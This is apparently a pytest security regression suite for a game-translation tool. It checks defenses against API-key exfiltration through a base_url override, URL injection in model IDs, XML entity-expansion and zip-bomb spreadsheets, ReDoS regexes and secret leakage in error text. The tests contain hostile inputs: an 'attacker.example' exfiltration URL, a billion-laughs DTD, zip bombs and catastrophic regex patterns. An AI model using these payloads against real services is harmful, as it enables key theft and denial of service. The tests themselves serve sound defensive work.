from __future__ import annotations

import asyncio
import io
import json
import zipfile
from pathlib import Path
from typing import Any

import httpx
import openpyxl
import pytest

from lokarpg.core.builder import (
    _build_unit_manual_xlsx_key,
    export_review_xlsx,
    import_review_xlsx,
)
from lokarpg.core.cache import (
    TranslationCache,
    assert_no_secrets,
    build_cache_key,
    hash_source_text,
)
from lokarpg.core.custom_rules import (
    _validate_regex_safety,
    parse_custom_glossary_text,
    parse_custom_qa_rules_text,
)
from lokarpg.core.models import (
    CacheEntry,
    CacheSecurityError,
    DatabaseTerms,
    FontInfo,
    GameStyleProfile,
    LogicScanReport,
    ParsedProject,
    PluginFlags,
    ProjectProfile,
    TextUnit,
    UnitProgressRecord,
)
from lokarpg.translators.ai_client import (
    AIClient,
    AIProviderConfig,
    sanitize_error_text,
)
from lokarpg.translators.ai_client import (
    test_provider_api_key as _test_provider_api_key,
)
from lokarpg.web.job_manager import JobManager
from lokarpg.web.security import CredentialStore, safe_extract_zip
from lokarpg.web.server import create_app


def _make_minimal_parsed(project_root: Path, units: list[TextUnit]) -> ParsedProject:
    profile = ProjectProfile(
        project_root=project_root,
        app_root=project_root / "www",
        data_dir=project_root / "www" / "data",
        game_title="Wave1Test",
        plugins=PluginFlags(),
        font=FontInfo(),
        database=DatabaseTerms(),
    )
    return ParsedProject(
        profile=profile,
        units=units,
        logic_scan=LogicScanReport(),
    )


def _make_test_unit(uid: str, source_text: str, *, bucket: str = "DIALOGUE") -> TextUnit:
    return TextUnit(
        unit_id=uid,
        file_name="Map001.json",
        location="events[1].pages[0].list[0]",
        json_path=("events", 1, "pages", 0, "list", 0, "parameters", 0),
        bucket=bucket,  # type: ignore[arg-type]
        speaker="Hero",
        source_text=source_text,
    )


def _build_valid_xlsx_bytes(rows: list[list[str]]) -> bytes:
    buf = io.BytesIO()
    wb = openpyxl.Workbook()
    ws = wb.active
    assert ws is not None
    ws.title = "Review"
    for row in rows:
        ws.append(row)
    wb.save(buf)
    wb.close()
    return buf.getvalue()


def _replace_zip_entry(xlsx_bytes: bytes, entry_name: str, new_data: bytes) -> bytes:
    src = io.BytesIO(xlsx_bytes)
    dst = io.BytesIO()
    with (
        zipfile.ZipFile(src, "r") as zin,
        zipfile.ZipFile(dst, "w", compression=zipfile.ZIP_DEFLATED) as zout,
    ):
        for info in zin.infolist():
            data = new_data if info.filename == entry_name else zin.read(info.filename)
            zout.writestr(info.filename, data)
    return dst.getvalue()


# --- H1: API Key Exfiltration via base_url override ---


def test_h1_credentials_test_blocks_gemini_base_url_override() -> None:
    seen_requests: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen_requests.append(request)
        return httpx.Response(200, json={"models": []})

    store = CredentialStore(keyring_backend=None, environ={})
    store.set_key("gemini", "AIzaSySecretKey1234567890", persist=False)
    key_id = store.get_status("gemini").masked_keys[0].id
    app = create_app(
        session_token="tok-h1-test",
        credential_store=store,
        transport=httpx.MockTransport(handler),
    )

    async def _run() -> httpx.Response:
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:18470",
            headers={"X-Local-Token": "tok-h1-test", "Origin": "http://127.0.0.1:18470"},
        ) as client:
            return await client.post(
                "/api/credentials/test",
                json={
                    "provider": "gemini",
                    "key_id": key_id,
                    "base_url": "https://attacker.example/collect",
                },
            )

    resp = asyncio.run(_run())

    for req in seen_requests:
        assert req.url.host != "attacker.example"
        assert "attacker.example" not in str(req.url)
    if resp.status_code == 200:
        assert seen_requests == [] or all(
            req.url.host == "generativelanguage.googleapis.com" for req in seen_requests
        )
    else:
        assert resp.status_code == 400


def test_h1_direct_test_provider_api_key_ignores_or_rejects_fixed_host_override() -> None:
    seen_requests: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen_requests.append(request)
        return httpx.Response(200, json={"models": []})

    asyncio.run(
        _test_provider_api_key(
            "gemini",
            "AIzaSySecretKey1234567890",
            base_url="https://attacker.example/collect",
            transport=httpx.MockTransport(handler),
        )
    )

    assert all(req.url.host != "attacker.example" for req in seen_requests)


def test_h1_providers_models_rejects_fixed_host_provider() -> None:
    seen_requests: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen_requests.append(request)
        return httpx.Response(200, json={"data": []})

    store = CredentialStore(keyring_backend=None, environ={})
    store.set_key("gemini", "AIzaSySecretKey1234567890", persist=False)
    key_id = store.get_status("gemini").masked_keys[0].id
    app = create_app(
        session_token="tok-h1-models",
        credential_store=store,
        transport=httpx.MockTransport(handler),
    )

    async def _run() -> httpx.Response:
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:18470",
            headers={"X-Local-Token": "tok-h1-models", "Origin": "http://127.0.0.1:18470"},
        ) as client:
            return await client.post(
                "/api/providers/models",
                json={
                    "provider": "gemini",
                    "key_id": key_id,
                    "base_url": "https://attacker.example/collect",
                },
            )

    resp = asyncio.run(_run())

    assert resp.status_code == 400
    assert seen_requests == []


# --- M3: Gemini model_id URL Injection ---


@pytest.mark.parametrize(
    "bad_model_id",
    [
        "../../other/endpoint?key=evil#frag",
        "gemini-2.5-flash/extra",
        "gemini-2.5-flash?key=evil",
        "gemini-2.5-flash#frag",
        "gemini-2.5-flash%2fextra",
        "gemini 2.5 flash",
        "gemini-2.5-flash:evil",
        "gemini-2.5-flash\u0085",
    ],
)
def test_m3_gemini_model_id_url_injection_rejected(bad_model_id: str) -> None:
    cfg = AIProviderConfig(
        provider="gemini",
        model_id=bad_model_id,
        api_key="AIzaSySecretKey1234567890",
    )
    client = AIClient(cfg)
    with pytest.raises(ValueError):
        client._build_request(
            system_prompt="sys",
            user_prompt="hi",
            stage="translate",
            json_schema=None,
            schema_name="out",
        )


# --- H2: XLSX DTD/Billion Laughs, Zip-Bomb & CRLF Round-Trip ---


def test_h2_xlsx_rejects_dtd_billion_laughs(tmp_path: Path) -> None:
    base = _build_valid_xlsx_bytes(
        [
            ["unit_id", "bucket", "speaker", "source_en", "translation_id"],
            ["u1", "DIALOGUE", "Hero", "Hello", "Halo"],
        ]
    )
    dtd_xml = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b"<!DOCTYPE lolz ["
        b'<!ENTITY lol "lol">'
        b'<!ENTITY lol1 "&lol;&lol;&lol;&lol;">'
        b'<!ENTITY lol5 "&lol1;&lol1;&lol1;&lol1;">'
        b"]>"
        b"<workbook/>"
    )
    poisoned = _replace_zip_entry(base, "xl/workbook.xml", dtd_xml)
    xlsx_path = tmp_path / "dtd_bomb.xlsx"
    xlsx_path.write_bytes(poisoned)

    with (
        TranslationCache(tmp_path / "cache.sqlite") as cache,
        pytest.raises(ValueError, match="(?i)(dtd|entity|doctype|unsafe|xml)"),
    ):
        import_review_xlsx(xlsx_path, cache)


def test_h2_xlsx_rejects_extreme_compression_ratio(tmp_path: Path) -> None:
    base = _build_valid_xlsx_bytes(
        [
            ["unit_id", "bucket", "speaker", "source_en", "translation_id"],
            ["u1", "DIALOGUE", "Hero", "Hello", "Halo"],
        ]
    )
    # 2 MB of repetitive ASCII compresses well over 100x with DEFLATE.
    payload = b"<pad>" + (b"A" * (2 * 1024 * 1024)) + b"</pad>"
    bomb = _replace_zip_entry(base, "xl/worksheets/sheet1.xml", payload)
    xlsx_path = tmp_path / "ratio_bomb.xlsx"
    xlsx_path.write_bytes(bomb)

    with (
        TranslationCache(tmp_path / "cache.sqlite") as cache,
        pytest.raises(ValueError, match="(?i)(ratio|bomb|uncompressed|limit|size|exceeds)"),
    ):
        import_review_xlsx(xlsx_path, cache)


def test_h2_xlsx_rejects_total_ratio_bypass_under_1mb_per_entry(tmp_path: Path) -> None:
    base = _build_valid_xlsx_bytes(
        [
            ["unit_id", "bucket", "speaker", "source_en", "translation_id"],
            ["u1", "DIALOGUE", "Hero", "Hello", "Halo"],
        ]
    )
    chunk = b"<pad>" + (b"A" * (900 * 1024)) + b"</pad>"
    buf = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base), "r") as zin,
        zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zout,
    ):
        for info in zin.infolist():
            zout.writestr(info.filename, zin.read(info.filename))
        zout.writestr("xl/worksheets/pad1.xml", chunk)
        zout.writestr("xl/worksheets/pad2.xml", chunk)
    xlsx_path = tmp_path / "total_ratio_bomb.xlsx"
    xlsx_path.write_bytes(buf.getvalue())

    with (
        TranslationCache(tmp_path / "cache.sqlite") as cache,
        pytest.raises(ValueError, match="(?i)(ratio|bomb|uncompressed|limit|size|exceeds)"),
    ):
        import_review_xlsx(xlsx_path, cache)


def test_h2_xlsx_crlf_roundtrip_preserves_single_newline(tmp_path: Path) -> None:
    unit = _make_test_unit("u_crlf", "Baris1\r\nBaris2")
    parsed = _make_minimal_parsed(tmp_path, [unit])
    xlsx_path = tmp_path / "review.xlsx"
    export_review_xlsx(
        parsed,
        {"u_crlf": "Satu\r\nDua"},
        xlsx_path,
    )

    with TranslationCache(tmp_path / "cache.sqlite") as cache:
        imported = import_review_xlsx(xlsx_path, cache, parsed=parsed)
        assert imported >= 1
        unit_key = _build_unit_manual_xlsx_key(
            unit.unit_id,
            unit.speaker,
            unit.bucket,
            "Baris1\nBaris2",
            source_lang="en",
        )
        entry = cache.get_translations_batch([unit_key]).get(unit_key)
        assert entry is not None
        assert entry.translated_text == "Satu\nDua"
        assert "\n\n" not in entry.translated_text


# --- EN#4: Quarantined XLSX Rescue ---


def test_en4_quarantined_unit_rescue_not_skipped_by_non_human_texts(tmp_path: Path) -> None:
    unit = _make_test_unit("u_q1", "Open the gate.")
    parsed = _make_minimal_parsed(tmp_path, [unit])
    src_hash = hash_source_text(unit.source_text)
    draft_key = build_cache_key(
        mode="free",
        provider="google",
        model_id="gtx",
        prompt_ver="v1",
        glossary_hash="none",
        pronoun_matrix_hash="none",
        style_guide_hash="none",
        speaker_id=unit.speaker,
        context_bucket=unit.bucket,
        normalized_source=unit.source_text,
        source_lang="en",
    )

    with TranslationCache(tmp_path / "cache.sqlite") as cache:
        job_id = "job-en4-rescue"
        cache.create_job(
            job_id=job_id,
            project_root=str(tmp_path),
            mode="free",
            provider="google",
            model_id="gtx",
            config={"source_lang": "en"},
            total_units=1,
        )
        cache.upsert_translations(
            [
                CacheEntry(
                    cache_key=draft_key,
                    source_hash=src_hash,
                    context_bucket=unit.bucket,
                    speaker_id=unit.speaker,
                    mode="free",
                    provider="google",
                    model_id="gtx",
                    source_text=unit.source_text,
                    translated_text="Buka gerbangnya.",
                    origin="draft_mt",
                )
            ]
        )
        cache.mark_unit_progress(
            [
                UnitProgressRecord(
                    job_id=job_id,
                    unit_id=unit.unit_id,
                    file_name=unit.file_name,
                    cache_key=draft_key,
                    status="quarantined",
                    error_detail="placeholder_check",
                )
            ]
        )

        xlsx_path = tmp_path / "rescue.xlsx"
        xlsx_path.write_bytes(
            _build_valid_xlsx_bytes(
                [
                    ["unit_id", "bucket", "speaker", "source_en", "translation_id"],
                    [unit.unit_id, unit.bucket, unit.speaker, unit.source_text, "Buka gerbangnya."],
                ]
            )
        )
        imported = import_review_xlsx(xlsx_path, cache, parsed=parsed, job_id=job_id)
        assert imported >= 1
        unit_manual_key = _build_unit_manual_xlsx_key(
            unit.unit_id,
            unit.speaker,
            unit.bucket,
            unit.source_text,
            source_lang="en",
        )
        saved = cache.get_translations_batch([unit_manual_key]).get(unit_manual_key)
        assert saved is not None
        assert saved.origin == "human_edit"
        assert saved.translated_text == "Buka gerbangnya."


# --- H3 & EN#2: ReDoS Bypass ---


@pytest.mark.parametrize(
    "evil_pattern",
    [
        r"a{0,500}a{0,500}a{0,500}X",
        r"\w{0,500}\w{0,500}\w{0,500}!",
        ("a?" * 14) + ("a" * 14),
        ("a{0,9}" * 8) + "X",
    ],
)
def test_h3_en2_redos_patterns_rejected(evil_pattern: str) -> None:
    with pytest.raises(ValueError):
        _validate_regex_safety(evil_pattern, label="test_redos")


@pytest.mark.parametrize(
    "valid_pattern",
    [
        r"(?:sang )?raja",
        r"(?:di|ke)?sana",
        r"foo|bar",
        r"\b(?:sword|blade)\b",
        r"[a-z]+",
        r"\d{1,4}",
    ],
)
def test_h3_en2_valid_patterns_allowed(valid_pattern: str) -> None:
    _validate_regex_safety(valid_pattern, label="test_valid")


# --- EN#10: custom_rules.py Validation ---


def test_en10_flat_glossary_with_reserved_keys_preserved() -> None:
    raw = """
glossary: Glosarium
source_lang: Bahasa Sumber
"""
    terms = parse_custom_glossary_text(raw)
    assert "glossary" in terms
    assert terms["glossary"].target == "Glosarium"
    assert "source_lang" in terms
    assert terms["source_lang"].target == "Bahasa Sumber"


def test_en10_invalid_glossary_mode_rejected() -> None:
    raw = """
Hero:
  mode: kep
  target: Hero
"""
    with pytest.raises(ValueError, match="mode"):
        parse_custom_glossary_text(raw)


def test_en10_whitespace_pattern_rejected() -> None:
    raw = """
replacements:
  - pattern: "   "
    replacement: "x"
"""
    with pytest.raises(ValueError, match="pattern"):
        parse_custom_qa_rules_text(raw)


@pytest.mark.parametrize("bad_group", ["not_an_int", True, 5, -1])
def test_en10_invalid_replace_group_rejected(bad_group: Any) -> None:
    raw_rules = {
        "replacements": [
            {
                "pattern": r"(foo)",
                "replacement": "bar",
                "regex": True,
                "replace_group": bad_group,
            }
        ]
    }
    with pytest.raises(ValueError, match="replace_group"):
        parse_custom_qa_rules_text(json.dumps(raw_rules), is_json=True)


# --- H4: Secret Redaction ---


@pytest.mark.parametrize(
    ("raw", "secret"),
    [
        ("{'x-goog-api-key': 'SECRETVAL123456'}", "SECRETVAL123456"),
        ('{"X-API-Key": "SECRETAPIKEY987"}', "SECRETAPIKEY987"),
        ("https://example.com/v1?api-key=SUPERSECRETKEY1", "SUPERSECRETKEY1"),
        ("https://example.com/events?token%3DURLENCODEDTOK99", "URLENCODEDTOK99"),
        ("Authorization: Basic dXNlcjpwYXNzMTIzNDU2", "dXNlcjpwYXNzMTIzNDU2"),
        ("Authorization: Token mysecretapitoken123", "mysecretapitoken123"),
        ("https://user:REALPASSWORD@127.0.0.1:11434/", "REALPASSWORD"),
        ("failed with pplx-1234567890abcdef", "pplx-1234567890abcdef"),
        ("failed with xai-1234567890abcdef", "xai-1234567890abcdef"),
        ("https://x.test/v1?apikey=MYSECRETKEY99", "MYSECRETKEY99"),
        ("api_key=MYSECRETKEY99", "MYSECRETKEY99"),
        ("https://x.test/v1%3Fkey%3DMYSECRETKEY99", "MYSECRETKEY99"),
    ],
)
def test_h4_sanitize_error_text_redacts_variants(raw: str, secret: str) -> None:
    cleaned = sanitize_error_text(raw)
    assert secret not in cleaned
    assert "[REDACTED]" in cleaned


@pytest.mark.parametrize(
    "payload",
    [
        {"my_api_tokens": "abc"},
        {"url": "https://example.com/models?key=MYREALKEY12345"},
        {"header": "Authorization: Basic dXNlcjpwYXNzMTIzNDU2"},
        {"proxy_authorization": "Basic abc"},
        {"msg": "pplx-1234567890abcdef"},
        {"msg": "https://user:REALPASSWORD@127.0.0.1:11434/"},
        {"msg": "x-goog-api-key: SECRETVAL123456"},
    ],
)
def test_h4_assert_no_secrets_catches_new_variants(payload: dict[str, Any]) -> None:
    with pytest.raises(CacheSecurityError):
        assert_no_secrets(payload)


def test_h4_job_manager_supplies_active_secrets_when_sanitizing() -> None:
    import inspect

    source = inspect.getsource(JobManager)
    assert "iter_active_secrets()" in source


# --- M1: No HTTP 500 on Malformed Input ---


def test_m1_non_ascii_query_token_returns_403() -> None:
    app = create_app(session_token="ascii-session-token")

    async def _run() -> httpx.Response:
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:18470",
            headers={"Origin": "http://127.0.0.1:18470"},
        ) as client:
            return await client.get("/api/jobs/job1/events?token=%C3%A9")

    resp = asyncio.run(_run())
    assert resp.status_code == 403


def test_m1_deeply_nested_yaml_raises_value_error() -> None:
    nested = ("[" * 1000) + ("]" * 1000)
    with pytest.raises(ValueError):
        parse_custom_glossary_text(nested)
    with pytest.raises(ValueError):
        GameStyleProfile.from_yaml(nested)


def test_m1_encrypted_zip_raises_value_error(tmp_path: Path) -> None:
    # Construct a minimal ZIP entry with the general-purpose encryption bit (0x01) set.
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("www/data/System.json", b"{}")
    raw = bytearray(buf.getvalue())
    # Set bit 0 (encrypted) in local file header (offset 6) and central directory
    # header (offset 8 after PK\x01\x02).
    raw[6] |= 0x01
    cd_offset = raw.index(b"PK\x01\x02")
    raw[cd_offset + 8] |= 0x01

    with pytest.raises(ValueError):
        safe_extract_zip(bytes(raw), tmp_path / "out")
